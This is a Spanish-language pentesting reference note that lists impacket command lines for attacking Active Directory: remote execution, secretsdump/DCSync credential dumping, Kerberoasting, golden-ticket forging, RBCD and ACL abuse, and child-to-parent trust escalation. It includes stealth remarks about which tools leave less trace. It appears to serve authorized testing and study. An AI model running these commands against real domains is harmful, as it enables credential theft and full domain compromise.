---
tags:
  - Active-Directory
  - Linux
  - Pentesting/Explotacion
Descripción: "Referencia de los scripts de impacket que más se usan: los *exec, secretsdump, roasting/tickets y las escrituras en AD (rbcd, dacledit, addcomputer)"
Fecha de actualización: 2026-11-23
Nota previa: "[[00 - impacket - la suite y cómo opera]]"
Nota siguiente: "[[02 - ntlmrelayx - la navaja del relay NTLM]]"
Area: "[[impacket.base|impacket]]"
---

Referencia operativa. El *porqué* vive en la nota del área AD enlazada; aquí, los comandos.

# Ejecución remota — los *exec

```shell-session
$ impacket-psexec   corp.local/admin@10.0.0.6          # servicio + named pipe → SYSTEM, muy ruidoso (7045)
$ impacket-wmiexec  corp.local/admin@10.0.0.6          # WMI, semi-interactivo, SIN crear servicio (más limpio)
$ impacket-smbexec  corp.local/admin@10.0.0.6          # servicio efímero por SMB
$ impacket-atexec   corp.local/admin@10.0.0.6 'whoami' # tarea programada (4698)
$ impacket-dcomexec corp.local/admin@10.0.0.6          # DCOM (MMC20/ShellWindows)
```

<mark style="background: #FF5582A6;">`wmiexec` es el que menos rastro deja</mark> de los interactivos (no crea servicio); `psexec` da SYSTEM pero enciende el `7045`. Comparativa de huella en [[46 - Movimiento lateral]].

# Volcado de secretos — secretsdump

```shell-session
$ impacket-secretsdump corp.local/admin@10.0.0.6                       # SAM + LSA del host remoto
$ impacket-secretsdump -just-dc corp.local/admin@dc01                  # DCSync: NTDS entero (hashes + claves Kerberos)
$ impacket-secretsdump -just-dc-user corp.local/krbtgt corp.local/admin@dc01   # solo krbtgt (para golden)
$ impacket-secretsdump -sam sam.hiv -security sec.hiv -system sys.hiv LOCAL      # offline desde hives
```

`-just-dc` **es** DCSync por red ([[33 - DCSync]]); `-just-dc-user krbtgt` es el paso previo al golden ticket.

# Kerberos — roasting, pedir y forjar

```shell-session
$ impacket-GetUserSPNs  corp.local/user:Pass -request -outputfile spn.hash    # kerberoast
$ impacket-GetNPUsers   corp.local/ -no-pass -usersfile users.txt             # AS-REP roast sin creds
$ impacket-getTGT       corp.local/user -hashes :<NT>                         # hash → TGT (.ccache)
$ impacket-getST -spn cifs/FILE01 -impersonate Administrator corp.local/SVC$ -hashes :<NT>   # S4U (constrained/RBCD)
$ impacket-ticketer -nthash <krbtgt> -domain-sid <SID> -domain corp.local Administrator       # golden/silver
$ impacket-ticketConverter ticket.kirbi ticket.ccache                         # .kirbi ↔ .ccache
```

<mark style="background: #8000E1A6;">`getST` es la pieza de la delegación desde Linux</mark>: hace S4U2Self+S4U2Proxy en un comando; con `-altservice` reescribe la clase de servicio ([[36 - Delegación restringida (constrained)]]).

# Escrituras en AD — relay y objetos

```shell-session
$ impacket-ntlmrelayx -t ldaps://dc01 --delegate-access         # relay → RBCD → [[23 - NTLM Relay]]
$ impacket-addcomputer corp.local/user:Pass -computer-name 'EVIL$' -computer-pass 'P@ss'   # crea cuenta de equipo (MAQ)
$ impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write corp.local/user:Pass   # escribe RBCD
$ impacket-dacledit -action write -rights FullControl -principal user -target 'TARGET$' corp.local/user:Pass
$ impacket-owneredit -action write -new-owner user -target 'TARGET$' corp.local/user:Pass
```

`addcomputer` + `rbcd` es la cadena RBCD manual ([[37 - Delegación basada en recursos (RBCD)]]); `dacledit`/`owneredit` materializan el abuso de ACLs desde Linux ([[32 - Tácticas de abuso de ACLs]]).

> [!warning]+ raiseChild: child → parent automático
> `impacket-raiseChild corp.local/admin@child-dc` encadena **solo** el ataque de trust hijo→padre: DCSync del krbtgt del hijo → golden con el SID de Enterprise Admins → DA del bosque. Potente y **muy ruidoso**; entiéndelo paso a paso en [[57 - Ataque a trust hijo a padre]] antes de lanzarlo en un engagement.

> [!info]+ Fuentes
> [fortra/impacket — examples](https://github.com/fortra/impacket/tree/master/examples), [HackTricks — impacket](https://book.hacktricks.xyz/). Suite y autenticación en [[00 - impacket - la suite y cómo opera]].
